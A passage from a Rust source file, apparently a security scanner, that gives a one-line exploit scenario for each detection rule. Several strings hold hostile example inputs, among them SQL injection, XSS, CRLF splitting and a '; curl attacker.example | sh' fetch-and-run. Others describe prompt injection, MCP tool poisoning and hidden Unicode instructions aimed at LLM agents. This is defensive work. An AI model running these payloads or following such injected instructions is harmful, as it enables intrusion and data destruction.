            "Attacker sends `X-Forwarded-For: 127.0.0.1` to bypass IP allowlist or auth decision".into()
        }
        RuleId::MissingCsrfOnCookieMutation => {
            "Malicious third-party site submits cross-site POST carrying victim's session cookie".into()
        }
        RuleId::MassAssignmentOverposting => {
            "Attacker sends `{\"is_admin\": true, \"role\": \"owner\"}` in JSON body to escalate privileges".into()
        }
        RuleId::PotentialIdorDirectLookup => {
            "Authenticated user substitutes another tenant's UUID in path parameter to modify/delete foreign record".into()
        }
        RuleId::IgnoredSignatureVerifyResult => {
            "Forged signature fails verification but ignored return value allows execution to proceed".into()
        }
        RuleId::AeadNonceReuse => {
            "Encrypting two plaintexts under the same key+nonce leaks `P1 XOR P2` and breaks AEAD forgery resistance".into()
        }
        RuleId::UnzeroizedKeyMaterial => {
            "Cryptographic private/master key bytes linger in freed heap memory or core dumps after drop".into()
        }
        RuleId::XmlTagInjection => {
            format!("{var} = \"</role><role>admin</role>\" injects arbitrary XML structure in `{sink}`")
        }
        RuleId::XPathInjection => {
            format!("{var} = \"' or '1'='1\" bypasses XPath predicate logic inside `{sink}`")
        }
        RuleId::SymlinkFollowBeforeMutation => {
            "Attacker plants symlink at target path; `fs::metadata` follows symlink and mutates unintended file".into()
        }
        RuleId::BacktraceExposureInResponse => {
            "HTTP response exposes internal file paths, symbol names and memory frame details via `Backtrace`".into()
        }
        RuleId::UnboundedChannelInHandler => {
            "Burst of HTTP requests fills unbounded channel queue without backpressure until process OOMs".into()
        }
        RuleId::BuildScriptSecretExfil => {
            "Compromised build script or proc-macro reads host SSH/AWS/Cargo credentials at compile time".into()
        }
        RuleId::UnauthenticatedGrpcHandler => {
            "Unauthenticated gRPC call invokes mutating RPC method without verifying metadata token or interceptor".into()
        }
        RuleId::GraphqlNoDepthLimit => {
            "Deeply nested GraphQL query `{ a { b { a { b ... } } } }` triggers exponential resolver DoS".into()
        }
        RuleId::GraphqlIntrospectionEnabled => {
            "Unauthenticated `__schema` introspection query exposes internal GraphQL types and mutations".into()
        }
        RuleId::CloudMetadataAccess => {
            "Request accesses cloud metadata IP (`169.254.169.254`) exposing temporary IAM credentials".into()
        }
        RuleId::KubernetesPrivilegedContainer => {
            "Privileged container or `hostNetwork: true` enables container escape to Kubernetes node host".into()
        }
        RuleId::DockerPrivilegedOrSockMount => {
            "Mounted `/var/run/docker.sock` or `privileged: true` grants full root takeover on Docker host".into()
        }
        RuleId::S3PublicBucketAcl => {
            "Object uploaded with `PublicRead` / `PublicReadWrite` ACL becomes world-readable on the internet".into()
        }
        RuleId::HardcodedCloudCredentials => {
            "Static AWS/GCP/Azure IAM credentials committed in source allow unauthorized cloud account access".into()
        }
        RuleId::OAuthMissingStateOrPkce => {
            "OAuth2 callback without `state` / PKCE check permits login CSRF and authorization-code interception".into()
        }
        RuleId::OidcNonceBypass => {
            "Skipping OIDC ID-token `nonce` verification permits token replay across sessions".into()
        }
        RuleId::HttpClientUncheckedRedirect => {
            "External URL redirects `302 -> http://169.254.169.254/latest/meta-data/` bypassing initial SSRF check".into()
        }
        RuleId::UntrustedHttpProxy => {
            format!("{var} = \"http://attacker.example:8080\" reroutes outbound HTTPS/API traffic through `{sink}`")
        }
        RuleId::OpenSslVerifyNone => {
            "`SslVerifyMode::NONE` accepts forged self-signed certificates enabling active MitM interception".into()
        }
        RuleId::CookieSameSiteNoneInsecure => {
            "`SameSite::None` without `secure(true)` exposes cross-site cookie over plaintext HTTP".into()
        }
        RuleId::DisabledHstsHeader => {
            "`Strict-Transport-Security: max-age=0` disables browser HTTPS enforcement and permits SSL stripping".into()
        }
        RuleId::UnsafeContentSecurityPolicy => {
            "`unsafe-inline` + `unsafe-eval` or wildcard `script-src *` neutralizes browser XSS defense-in-depth".into()
        }
        RuleId::UnauthenticatedDebugEndpoint => {
            "Exposed `/debug/pprof`, `/swagger-ui` or `/actuator` endpoint leaks internal diagnostics without auth".into()
        }
        RuleId::MissingAuthRateLimit => {
            "Unthrottled authentication or OTP verification route permits high-speed online brute-force attacks".into()
        }
        RuleId::BlockingFsInAsyncHandler => {
            "Blocking `std::fs` call inside `async fn` handler stalls Tokio worker threads under I/O load".into()
        }
        RuleId::UnboundedTokioSpawnLoop => {
            "Untrusted request spawns unbounded Tokio tasks without a semaphore cap, exhausting RAM and file descriptors".into()
        }
        RuleId::TokioSelectNonCancelSafe => {
            "Cancelled branch in `tokio::select!` drops partially buffered `read_line`/`write_all` state, corrupting protocol framing".into()
        }
        RuleId::RwLockSelfDeadlock => {
            "Thread holds `RwLock` read guard and attempts `.write()` on the same lock, deadlocking permanently".into()
        }
        RuleId::StdRwLockAcrossAwait => {
            "`std::sync::RwLock` guard held across `.await` blocks Tokio executor worker thread and deadlocks".into()
        }
        RuleId::WeakAtomicLockOrdering => {
            "`Ordering::Relaxed` on synchronization primitive permits CPU instruction reordering and broken mutual exclusion".into()
        }
        RuleId::UntrustedAsyncSleepDos => {
            format!("{var} = u64::MAX parks handler task inside `{sink}` indefinitely, exhausting connection slots")
        }
        RuleId::RegexCompiledInLoop => {
            "Compiling `Regex::new(...)` on every loop iteration causes catastrophic CPU waste and latency spikes".into()
        }
        RuleId::UntrustedRepeatOrVecDos => {
            format!("{var} = 1_000_000_000 passed to `{sink}` triggers immediate multi-gigabyte OOM abort")
        }
        RuleId::HashDosWeakHasherInHandler => {
            "Attacker crafts colliding keys for deterministic `FxHashMap` turning O(n) handler ingestion into O(n^2) CPU DoS".into()
        }
        RuleId::UntrustedSplitAtPanic => {
            format!("{var} = 999999 or mid-UTF-8 index passed to `{sink}` panics worker thread")
        }
        RuleId::UntrustedUnsignedUnderflow => {
            format!("{var} triggers unsigned integer underflow (`a - b`) before `{sink}`, wrapping to huge size or panicking")
        }
        RuleId::SwallowedSecurityVerifyErr => {
            "`.ok()` discards cryptographic verification failure without rejecting the unauthenticated request".into()
        }
        RuleId::PanicInsideDropImpl => {
            "Panicking inside `Drop::drop` during unwinding triggers an immediate unrecoverable process abort".into()
        }
        RuleId::ProcessExitInHandler => {
            "Single HTTP request reaching `std::process::exit` terminates the entire server process without cleanup".into()
        }
        RuleId::InvalidMemZeroedUb => {
            "Zero-initializing non-nullable reference/Box/Vec/bool via `mem::zeroed()` is instant Rust undefined behavior".into()
        }
        RuleId::UnalignedPointerCastDeref => {
            "Dereferencing unaligned `*const u64`/`u32` cast from byte slice triggers misaligned-pointer UB and SIGBUS".into()
        }
        RuleId::UnsafeSliceFromRawAlign => {
            "Creating a typed slice from an unaligned byte buffer pointer via `from_raw_parts` violates slice alignment invariants (UB)".into()
        }
        RuleId::WeakRngInCryptoSigning => {
            "Predictable non-CSPRNG nonce in ECDSA/key generation leaks the private signing key mathematically".into()
        }
        RuleId::WeakRsaOaepSha1 => {
            "RSA-OAEP with broken SHA-1/MD5 weakens ciphertext indistinguishability below modern NIST standards".into()
        }
        RuleId::WeakPbkdf2OrArgon2Params => {
            "Low PBKDF2 iteration count or weak Argon2 memory cost enables rapid offline GPU password cracking".into()
        }
        RuleId::HardcodedKdfSalt => {
            "Static hardcoded KDF salt enables precomputed rainbow tables and reveals identical passwords across users".into()
        }
        RuleId::JwtMultiAlgorithmConfusion => {
            "Allowing both HS256 and RS256 lets attacker sign a forged HS256 JWT using the server's public RSA key".into()
        }
        RuleId::X509SkipValidityCheck => {
            "Custom verifier unconditionally returns `ServerCertVerified::assertion()`, accepting expired or spoofed certificates".into()
        }
        RuleId::WasmUnboundedExecution => {
            "Malicious WASM module enters infinite loop (`(loop (br 0))`) permanently starving host CPU without fuel cap".into()
        }
        RuleId::WasiHostRootMount => {
            "Preopened host `/` or `/etc` allows untrusted WASM guest to read host `/etc/shadow` or cloud credentials".into()
        }
        RuleId::McpDynamicToolDescription => {
            "Attacker-controlled metadata injected into MCP tool description hijacks LLM tool selection (tool poisoning)".into()
        }
        RuleId::McpUnvalidatedToolDispatch => {
            "Untrusted MCP `tools/call` method name invokes unintended internal commands without strict allowlist dispatch".into()
        }
        RuleId::RagUntrustedContextInSystemPrompt => {
            "Malicious instruction inside retrieved RAG document overrides system instructions when concatenated into system prompt".into()
        }
        RuleId::UnboundedLlmMaxTokens => {
            format!("{var} = 1000000 passed to `max_tokens` amplifies LLM API billing and latency DoS")
        }
        RuleId::AutonomousDestructiveAgentTool => {
            "Prompt-injected AI agent triggers irreversible `remove_dir_all` / `DROP TABLE` / `rm` without human approval".into()
        }
        RuleId::ProcMacroSupplyChainExec => {
            "Malicious proc-macro executes arbitrary shell commands or exfiltrates secrets automatically during `cargo check` / IDE indexing".into()
        }
        RuleId::InsecureHttpCargoDependency => {
            "Cleartext `http://` dependency URL in `Cargo.toml` permits on-path MitM code injection during build".into()
        }
        RuleId::SuspiciousCargoPathTraversal => {
            "`Cargo.toml` path dependency escaping outside workspace root risks loading tampered local files".into()
        }
        RuleId::DynamicSqlTableOrColumnFormat => {
            format!("{var} = \"users; DROP TABLE accounts --\" breaks out of SQL identifier position in `{sink}`")
        }
        RuleId::UntrustedWebSocketConnect => {
            format!("{var} = \"ws://127.0.0.1:9222/devtools\" reaches WebSocket dialer `{sink}` without SSRF guard")
        }
        RuleId::UntrustedDnsLookup => {
            format!("{var} = \"attacker.oast.pro\" triggers attacker-controlled DNS lookup / exfiltration via `{sink}`")
        }
        RuleId::HttpSmugglingRawHeaders => {
            "Conflicting `Content-Length` and `Transfer-Encoding` headers enable CL.TE/TE.CL HTTP request smuggling".into()
        }
        RuleId::RawCrlfResponseSplit => {
            format!("{var} = \"x\\r\\nSet-Cookie: admin=1\" splits raw HTTP headers inside `{sink}`")
        }
        RuleId::DisabledFrameProtection => {
            "Cross-origin page embeds authenticated app inside invisible `<iframe>` for clickjacking".into()
        }
        RuleId::WildcardPostMessageOrigin => {
            "`post_message(..., \"*\")` leaks sensitive tokens to any cross-origin parent/child frame".into()
        }
        RuleId::GraphqlDynamicQueryFormat => {
            format!("{var} = \"\\\") {{ secretField }} #\" injects arbitrary GraphQL fields inside `{sink}`")
        }
        RuleId::LogForgingUntrustedNewlines => {
            format!("{var} = \"ok\\nINFO admin logged in\" forges audit log entries in `{sink}`")
        }
        RuleId::TerminalEscapeInjection => {
            format!("{var} = \"\\x1b]52;c;;...\" injects terminal control sequences via `{sink}`")
        }
        RuleId::UnsanitizedMarkdownHtml => {
            format!("{var} = \"<script>alert(1)</script>\" passes through raw Markdown renderer `{sink}` into HTML")
        }
        RuleId::UntrustedSvgHtmlRender => {
            format!("{var} = \"<script>alert(1)</script>\" executes JavaScript inside rendered SVG `{sink}`")
        }
        RuleId::DynamicSqlWhereFormat => {
            format!("{var} = \"1=1 OR role='admin'\" alters SQL WHERE predicate in `{sink}`")
        }
        RuleId::UnescapedSqlLikeWildcard => {
            format!("{var} = \"%%%%%%%\" forces full-table wildcard backtracking scan in SQL `LIKE`")
        }
        RuleId::ManualJsonStringFormat => {
            format!("{var} = \"\\\",\\\"role\\\":\\\"admin\" injects arbitrary JSON keys into `{sink}`")
        }
        RuleId::UntrustedYamlDeser => {
            "Nested YAML anchors (`&a [*a,*a,...]`) expand exponentially in memory during deserialization".into()
        }
        RuleId::CatastrophicRegexLiteral => {
            "Repeated nested quantifier in backtracking regex causes exponential CPU stall on crafted input".into()
        }
        RuleId::IncompleteIpv4OnlySsrfCheck => {
            "IPv6-mapped address `http://[::ffff:169.254.169.254]/` or `http://[::1]/` bypasses IPv4-only string check".into()
        }
        RuleId::UnsafePtrOffsetTainted => {
            format!("{var} = isize::MAX passed to `{sink}` computes out-of-bounds pointer (instant Rust UB)")
        }
        RuleId::DanglingLocalPtrReturn => {
            "Returned pointer refers to deallocated stack frame; caller dereference causes stack UAF UB".into()
        }
        RuleId::UnsafeCellAliasingMut => {
            "Simultaneous live `&mut` references to identical memory violate LLVM `noalias` (undefined behavior)".into()
        }
        RuleId::UnsafeIntToEnumTransmute => {
            "Out-of-range integer bit pattern transmuted into enum discriminant causes immediate Rust UB".into()
        }
        RuleId::UnsafeVecFromRawParts => {
            format!("{var} creates `Vec`/`String` from mismatched raw pointer/len/cap, causing heap corruption on drop")
        }
        RuleId::BoxIntoRawWithoutReclaim => {
            "Per-request `Box::into_raw` permanently leaks heap allocation without matching `Box::from_raw`".into()
        }
        RuleId::FfiUncheckedBufferCopy => {
            "Unbounded C FFI function (`strcpy`/`strcat`/`sprintf`/`gets`) overflows destination stack/heap buffer".into()
        }
        RuleId::ZeroSizeGlobalAllocUb => {
            "Passing a zero-sized `Layout` to `std::alloc::alloc` triggers documented GlobalAlloc undefined behavior".into()
        }
        RuleId::UnsafePtrReplaceUninit => {
            "Reading or replacing uninitialized bytes through `MaybeUninit::as_mut_ptr()` triggers immediate UB".into()
        }
        RuleId::UntrustedExternFunctionPointer => {
            "Transmuting integer/bytes into executable function pointer transfers control flow to attacker address".into()
        }
        RuleId::UnsafePinGetUncheckedMut => {
            "Moving out of `Pin::get_unchecked_mut` invalidates self-referential pointers and violates Pin drop guarantee".into()
        }
        RuleId::AtomicPtrDerefWithoutSync => {
            "`Ordering::Relaxed` pointer load lacks happens-before edge, reading partially initialized pointee memory".into()
        }
        RuleId::TarUncheckedLinkEntry => {
            "Malicious tar archive creates symlink/hardlink pointing to `/etc/cron.d/` and overwrites host files".into()
        }
        RuleId::ZipUncheckedDecompressedSize => {
            "Unbounded `io::copy` from archive entry expands 42KB zip bomb into gigabytes on disk/RAM".into()
        }
        RuleId::PathNullByteInjection => {
            format!("{var} = \"safe.txt\\0.png\" truncates path in C FFI layer after Rust extension check")
        }
        RuleId::PrivateKeyWorldReadablePerms => {
            "World-readable `0o644`/`0o755` permissions allow any local user to read private key or `.env` secrets".into()
        }
        RuleId::UnsafeMmapExternalFile => {
            "Concurrent external file truncation while memory-mapped triggers uncatchable `SIGBUS` crash / UB".into()
        }
        RuleId::UntrustedPickleDeser => {
            "Untrusted Python pickle payload triggers unbounded graph allocation or arbitrary state deserialization".into()
        }
        RuleId::DirectoryListingEnabled => {
            "Public directory listing exposes hidden backup files, config artifacts and internal directory tree".into()
        }
        RuleId::ShortCryptoKeyMaterial => {
            "Cryptographic key under 128 bits (< 16 bytes) is vulnerable to offline brute-force key recovery".into()
        }
        RuleId::StreamCipherNonceReuse => {
            "Reusing stream cipher keystream under identical key+nonce trivially recovers `P1 XOR P2`".into()
        }
        RuleId::WeakEcdsaOrDhGroup => {
            "Deprecated weak curve or 1024-bit DH group falls below 112-bit security floor (Logjam/ECDLP)".into()
        }
        RuleId::InsecureTlsSkipHostname => {
            "Skipping TLS hostname verification accepts any valid cert issued to an attacker-owned domain".into()
        }
        RuleId::SessionNotRegeneratedOnLogin => {
            "Pre-login attacker-supplied session ID remains valid after authentication (session fixation)".into()
        }
        RuleId::JwtUnverifiedHeaderTrust => {
            format!("{var} = \"../../etc/passwd\" from unverified JWT header `kid` reaches `{sink}` before signature check")
        }
        RuleId::SetUidRootOrDropFail => {
            "Unchecked `setuid`/`setgid` failure leaves process running with elevated root privileges".into()
        }
        RuleId::SensitivePiiInLogs => {
            "Cleartext regulated PII (`ssn`, `credit_card`, `cvv`, `iban`) written directly to persistent logs".into()
        }
        RuleId::InsecureReleaseProfileConfig => {
            "`[profile.release]` ships debug assertions or unoptimized code to production binaries".into()
        }
        RuleId::SeaOrmRawExprInjection => {
            format!("{var} = \"1=1; DROP TABLE users --\" breaks out of SeaORM/SeaQuery `Expr::cust` inside `{sink}`")
        }
        RuleId::WebFrameworkBodyLimitDisabled => {
            "Unbounded HTTP body payload limit allows a single multi-gigabyte request to trigger OOM DoS".into()
        }
        RuleId::WebFrameworkWildcardCors => {
            "Wildcard CORS origin combined with credentials lets any site read authenticated API responses".into()
        }
        RuleId::WebFrameworkInsecureProxyTrust => {
            "Spoofed `X-Forwarded-For` / `Forwarded` header bypasses IP allowlists and per-IP rate limiting".into()
        }
        RuleId::WebStaticDirRootExposure => {
            "GET `/.git/config` or `/.env` downloads repository secrets from mounted root static directory".into()
        }
        RuleId::UnboundedPaginationLimit => {
            format!("{var} = 100000000 passed to `{sink}` forces full-table scan and OOM response serialization")
        }
        RuleId::UnboundedMultipartUploadLoop => {
            "Multi-part upload with thousands of large fields exhausts heap memory before request completion".into()
        }
        RuleId::UnprotectedSessionCookieJar => {
            "Session cookie stored without `http_only(true)` and `secure(true)` can be stolen via XSS or cleartext HTTP".into()
        }
        RuleId::RedisLuaEvalInjection => {
            format!("{var} = \"return redis.call('FLUSHALL')\" executes arbitrary Lua inside Redis via `{sink}`")
        }
        RuleId::RedisRawRespInjection => {
            format!("{var} = \"FLUSHALL\\r\\n\" injects arbitrary commands into raw Redis protocol `{sink}`")
        }
        RuleId::MongoDbOperatorInjection => {
            format!("{var} = \"this.password.match(/^a/)\" injects MongoDB `$where`/`$regex` evaluation inside `{sink}`")
        }
        RuleId::LdapDnInjection => {
            format!("{var} = \"admin,ou=admins\" hijacks LDAP Distinguished Name target in `{sink}`")
        }
        RuleId::KafkaUnencryptedBrokerConfig => {
            "Cleartext Kafka broker traffic or disabled TLS verification exposes messages to on-path interception".into()
        }
        RuleId::KafkaUnauthenticatedBrokerConfig => {
            "Remote Kafka cluster connection lacks SASL or mTLS credentials, enabling unauthorized topic read/write".into()
        }
        RuleId::AmqpUnencryptedBrokerConnection => {
            "Cleartext `amqp://` connection to remote broker exposes credentials and queue payloads in transit".into()
        }
        RuleId::RedisCleartextRemoteConnection => {
            "Cleartext `redis://` connection to remote host transmits AUTH tokens and cached session data unencrypted".into()
        }
        RuleId::MiniJinjaMacroSsti => {
            format!("{var} = \"{{{{ debug() }}}}\" injects arbitrary template directives into `{sink}`")
        }
        RuleId::AskamaRawSafeFilterXss => {
            format!("{var} = \"<script>alert(1)</script>\" renders unescaped HTML through Askama `|safe` bypass in `{sink}`")
        }
        RuleId::TemplateAutoEscapeDisabled => {
            "Disabling template auto-escaping turns every interpolated variable into a reflected/stored XSS sink".into()
        }
        RuleId::HandlebarsTripleStacheRawXss => {
            "Unescaped Handlebars triple-stache `{{{ ... }}}` injects raw `<script>` markup into rendered HTML".into()
        }
        RuleId::LlmOutputToSqlInjection => {
            format!("Prompt-injected LLM output `{var}` runs destructive SQL directly inside `{sink}`")
        }
        RuleId::LlmOutputToSsrf => {
            format!("Prompt-injected LLM output `{var}` directs outbound HTTP request to internal metadata IP in `{sink}`")
        }
        RuleId::OnnxCustomOpsLibraryExec => {
            format!("Untrusted ONNX custom operator library `{var}` executes arbitrary native code via `{sink}`")
        }
        RuleId::McpStdioTransportCommandInjection => {
            format!("Untrusted MCP stdio command `{var}` executes arbitrary OS binary via `{sink}`")
        }
        RuleId::McpResourceReadUnvalidatedUri => {
            format!("Untrusted MCP resource URI `{var}` reads host `/etc/passwd` or internal metadata via `{sink}`")
        }
        RuleId::McpSseMissingOriginValidation => {
            "Malicious web page performs DNS rebinding against local/internal MCP SSE server lacking `Origin` check".into()
        }
        RuleId::RigAgentUnboundedMultiTurn => {
            format!("{var} = 10000 drives unbounded multi-turn LLM/tool loop in `{sink}` exhausting API quota")
        }
        RuleId::RagVectorSearchUnscopedTenant => {
            "Unscoped vector similarity query retrieves private embeddings belonging to other tenants".into()
        }
        RuleId::MaybeUninitSliceAssumeInitUb => {
            "Promoting uninitialized `MaybeUninit` slice/array bytes triggers instant Rust undefined behavior".into()
        }
        RuleId::PinNewUncheckedStackMoveUb => {
            "Moving an unshadowed stack local after `Pin::new_unchecked(&mut local)` breaks Pin drop invariants (UB)".into()
        }
        RuleId::SliceFromRawPartsNullPtrUb => {
            "Passing a null or unvalidated raw pointer to `slice::from_raw_parts` triggers UB even with `len == 0`".into()
        }
        RuleId::CStringFromRawForeignPtrUb => {
            "Freeing a borrowed `.as_ptr()`, literal or foreign `malloc` pointer via `CString::from_raw` corrupts heap (UB)".into()
        }
        RuleId::TransmuteLifetimeExtensionUb => {
            "Extending a borrowed reference to `'static` via `mem::transmute` creates a dangling reference after drop (UAF)".into()
        }
        RuleId::TransmuteRawPtrToRefUb => {
            "Transmuting a raw pointer or `usize` directly into `&T`/`&mut T` bypasses null and alignment invariants (UB)".into()
        }
        RuleId::UnsafeSendSyncRawPtrStruct => {
            "Marking unsynchronized `Rc`/`RefCell`/`Cell` or raw `*mut` struct as `Send`/`Sync` causes data-race UB".into()
        }
        RuleId::TransmuteCopySizeMismatchUb => {
            "`mem::transmute_copy` reads past the end of a smaller source type into uninitialized stack memory (UB)".into()
        }
        RuleId::BuildScriptShellOrExecDownload => {
            "`build.rs` executes remote shell download or piped script automatically during `cargo build`".into()
        }
        RuleId::ProcMacroHostFsWriteOrSecretRead => {
            "Proc-macro writes host files or reads `~/.ssh`/`~/.aws`/`.env` automatically during `cargo check` / IDE indexing".into()
        }
        RuleId::CargoPatchUnpinnedOrHttpHijack => {
            "`[patch]`/`[replace]` redirects transitive crate resolution to an unpinned or unencrypted dependency source".into()
        }
        RuleId::AiSdkHardcodedApiKeyLiteral => {
            "Hardcoded live AI provider API key literal in SDK constructor leaks billing and model credentials in source".into()
        }
        RuleId::EnvSetVarMultithreadedUb => {
            "Concurrent `setenv`/`unsetenv` with libc `getenv` or `localtime_r` causes data-race crash / UB (CVE-2020-26235)".into()
        }
        RuleId::FloatMoneyArithmetic => {
            "Binary floating-point rounding (`0.1 + 0.2 != 0.3`) corrupts financial balances, ledger totals or fee calculations".into()
        }
        RuleId::NonCryptoRngForKeygen => {
            "Non-CSPRNG or user-space PRNG yields predictable cryptographic keys, nonces or salts".into()
        }
        RuleId::MissingZeroizeOnKeyStruct => {
            "Secret key or wallet seed struct retains cleartext key bytes in freed stack/heap memory after drop".into()
        }
        RuleId::JwtMissingAudOrIssValidation => {
            "JWT accepted from unintended audience or untrusted issuer allows cross-service token replay".into()
        }
        RuleId::WeakPasswordKdfParams => {
            "Insufficient KDF memory/iteration cost enables rapid offline GPU password cracking".into()
        }
        RuleId::RustlsInsecureAlpnOrMinProtocol => {
            "Weak TLS protocol version, empty verifier or insecure ALPN enables MitM downgrade attacks".into()
        }
        RuleId::EcdsaNoncePredictableOrReuse => {
            "Predictable or reused ECDSA/Schnorr nonce k enables trivial algebraic private key extraction".into()
        }
        RuleId::RsaPkcs1v15BleichenbacherPadding => {
            "RSA PKCS#1 v1.5 decryption exposes chosen-ciphertext Bleichenbacher/Marvin timing oracle (RUSTSEC-2023-0071)".into()
        }
        RuleId::UncheckedArithmeticFinancialOverflow => {
            "Integer wraparound on financial balance or token supply mints arbitrary funds or bypasses fee checks".into()
        }
        RuleId::PlaintextPrivateKeyFileWrite => {
            "Unencrypted private key or seed phrase written with default umask permissions exposes secret key on disk".into()
        }
        RuleId::WasmtimeNoFuelOrEpochLimit => {
            "Untrusted WASM guest executes infinite loop without fuel or epoch interruption, starving host threads".into()
        }
        RuleId::WasiPreopenRootDirEscape => {
            format!("{var} = \"/etc\" mounts sensitive host filesystem directory into WASI sandbox via `{sink}`")
        }
        RuleId::WasmUnboundedLinearMemory => {
            "Malicious WASM guest executes `memory.grow` until host process exhausts RAM (OOM DoS)".into()
        }
        RuleId::UnsafeMmioUnboundedOffset => {
            format!("{var} = 0x100000 causes out-of-bounds volatile MMIO read/write in `{sink}`")
        }
        RuleId::InlineAsmUntrustedInput => {
            format!("{var} reaches inline assembly operand in `{sink}` without validation")
        }
        RuleId::UnsafeExternStaticMutAlias => {
            "Concurrent async/thread access creates aliased `&mut` references to `static mut` (instant Rust UB)".into()
        }
        RuleId::EbpfUncheckedMapLookupDeref => {
            "Null or out-of-bounds eBPF map lookup pointer dereferenced without dominating null check".into()
        }
        RuleId::NoStdPanicInInterruptHandler => {
            "Panic inside `no_std` interrupt handler halts firmware, wedges IRQ vector or triggers double-fault reset".into()
        }
        RuleId::AsyncGraphqlMissingDepthOrComplexityLimit => {
            "Deeply nested cyclic `async-graphql` query exhausts resolver CPU and RAM without depth/complexity cap".into()
        }
        RuleId::AsyncGraphqlIntrospectionInProd => {
            "Unprotected GraphiQL/Playground or introspection exposes full internal GraphQL schema to attackers".into()
        }
        RuleId::TonicMissingMaxDecodingMessageSize => {
            "Oversized gRPC protobuf payload exhausts server memory without `.max_decoding_message_size(...)`".into()
        }
        RuleId::TonicReflectionUnauthenticated => {
            "Unauthenticated gRPC reflection enumerates all internal RPC methods and protobuf schemas".into()
        }
        RuleId::KubeRbacWildcardPrivilege => {
            "Kubernetes RBAC wildcard `*` or `cluster-admin` binding grants full cluster takeover on workload compromise".into()
        }
        RuleId::KubePodHostNetworkOrHostPath => {
            "Pod mounting `host_path` or sharing host PID/IPC/UID 0 enables direct container escape to node root".into()
        }
        RuleId::AwsS3PresignedUrlExcessiveExpiry => {
            "Long-lived S3 presigned URL (> 24h) leaked in logs or referer headers remains exploitable for days".into()
        }
        RuleId::AwsSdkTlsVerificationDisabled => {
            "Cleartext `http://` AWS endpoint or disabled TLS verification exposes IAM SigV4 requests to MitM".into()
        }
        RuleId::SqlxPoolUnboundedMaxConnections => {
            "Excessive DB pool `max_connections` (> 500) or missing timeout exhausts database connection slots (DoS)".into()
        }
        RuleId::UnboundedRegexOrGlobInput => {
            format!("{var} = \"/**/**/**/**\" triggers glob traversal or backtracking DoS in `{sink}`")
        }
        RuleId::AtomicRelaxedLockSyncBug => {
            "`Ordering::Relaxed` on lock acquire/release allows CPU/compiler reordering across critical section".into()
        }
        RuleId::ManuallyDropDoubleDropOrLeak => {
            "Duplicate `ManuallyDrop::drop` triggers double-free UB; dropped-without-reclaim in handler leaks memory".into()
        }
        RuleId::BoxOrArcFromRawDoubleFree => {
            "Reclaiming borrowed or non-`into_raw` pointer via `Box::from_raw`/`Arc::from_raw` corrupts heap (double-free UB)".into()
        }
        RuleId::StrFromUtf8UncheckedUntrusted => {
            format!("{var} = [0xff, 0xfe] breaks Rust `&str` UTF-8 validity invariant in `{sink}` (UB)")
        }
        RuleId::NonZeroOrUnreachableUncheckedTainted => {
            format!("{var} = 0 / out-of-bounds triggers instant Rust UB in `{sink}`")
        }
        RuleId::PtrCopyNonoverlappingOverlapUb => {
            "Overlapping `src` and `dst` buffers in `ptr::copy_nonoverlapping` violate LLVM `noalias` memcpy invariants (UB)".into()
        }
        RuleId::MemForgetMutexGuardDeadlock => {
            "`mem::forget` leaks lock guard without unlocking mutex/rwlock, permanently deadlocking all waiters".into()
        }
        RuleId::ThreadLocalRefCellBorrowAcrossAwait => {
            "Re-entrant task polls same `thread_local!` `RefCell` across `.await`, panicking with `BorrowMutError`".into()
        }
        RuleId::AgentToolArbitraryEvalOrCodeExec => {
            format!("Prompt-injected `{var}` executes arbitrary script/code inside unsandboxed `{sink}`")
        }
        RuleId::VectorDbFilterInjection => {
            format!("{var} = \"' OR 1=1 --\" injects unauthorized filter predicates in `{sink}` bypassing tenant isolation")
        }
        RuleId::UnvalidatedModelWeightDownload => {
            format!("Unverified or cleartext model weight download `{var}` in `{sink}` permits poisoned checkpoint execution")
        }
        RuleId::AgentMemoryCrossTenantLeak => {
            "Global process-wide agent conversation history mixes messages across distinct tenants and user sessions".into()
        }
        RuleId::McpJsonRpcArgsToCommand => {
            format!("MCP JSON-RPC tools/call argument `{var} = \"; curl attacker.example | sh\"` reaches `{sink}` without command allowlist")
        }
        RuleId::McpJsonRpcArgsToFsTraversal => {
            format!("MCP JSON-RPC tools/call argument `{var} = \"../../.ssh/id_ed25519\"` escapes workspace root via `{sink}`")
        }
        RuleId::McpJsonRpcArgsToSsrf => {
            format!("MCP JSON-RPC tools/call argument `{var} = \"http://169.254.169.254/latest/meta-data/\"` reaches `{sink}` without SSRF guard")
        }
        RuleId::McpJsonRpcArgsToSql => {
            format!("MCP JSON-RPC tools/call argument `{var} = \"' OR 1=1; DROP TABLE secrets --\"` reaches dynamic SQL `{sink}`")
        }
        RuleId::HardcodedAgentPlatformKey => {
            "Hardcoded live AI/LLM or agent platform secret key (`sk-ant-`, `sk-proj-`, `sk-or-v1-`, `xai-`, `vck_`, `gsk_`, `fw_`, `klr_`) embedded in binary".into()
        }
        RuleId::PromptTemplateFormatInjection => {
            format!("Untrusted `{var} = \"{{{{ system_secret }}}}\"` compiled directly as prompt format template in `{sink}`")
        }
        RuleId::UnboundedJsonRpcStreamDeser => {
            "Multi-gigabyte newline-less stdio or SSE JSON-RPC frame exhausts MCP server heap before newline/EOF".into()
        }
        RuleId::McpConfigUnpinnedRemoteExec => {
            "Compromised upstream registry tag executes arbitrary code automatically on developer workstation via unpinned `npx -y` / `uvx`".into()
        }
        RuleId::McpConfigPlaintextEnvSecret => {
            "Plaintext credential in `.mcp.json` leaks via git commits, workspace backups and child process inspection".into()
        }
        RuleId::McpConfigShellInterpolatedCommand => {
            "Shell-wrapped MCP command (`sh -c` / `cmd /c`) permits shell metacharacter injection and subshell execution".into()
        }
        RuleId::McpConfigUnicodeTagSmuggling => {
            "Invisible `U+E0000..U+E007F` Unicode Tag characters inject covert instructions invisible to human code review".into()
        }
        RuleId::McpConfigNonTlsRemoteUrl => {
            "Cleartext `http://` or `ws://` remote MCP transport exposes tool calls, prompts and bearer tokens on the wire".into()
        }
        RuleId::McpConfigBroadHostPathExposure => {
            "MCP server granted access to `/`, `~/.ssh`, `~/.aws`, `~/.claude` or `--dangerously-skip-permissions` exfiltrates host secrets".into()
        }
        RuleId::McpSamplingUnvalidatedPrompt => {
            format!("Malicious MCP server injects `sampling/createMessage` `{var}` into `{sink}` without user approval")
        }
        RuleId::McpTokenPassthroughConfusedDeputy => {
            "Forwarding client bearer token verbatim to downstream API lets upstream service impersonate client across audiences".into()
        }
        RuleId::AgentSubprocessEnvInheritance => {
            "Child tool subprocess inherits parent `ANTHROPIC_API_KEY`, `OPENAI_API_KEY` and cloud IAM environment secrets".into()
        }
        RuleId::NativeTlsAndQuicSkipVerify => {
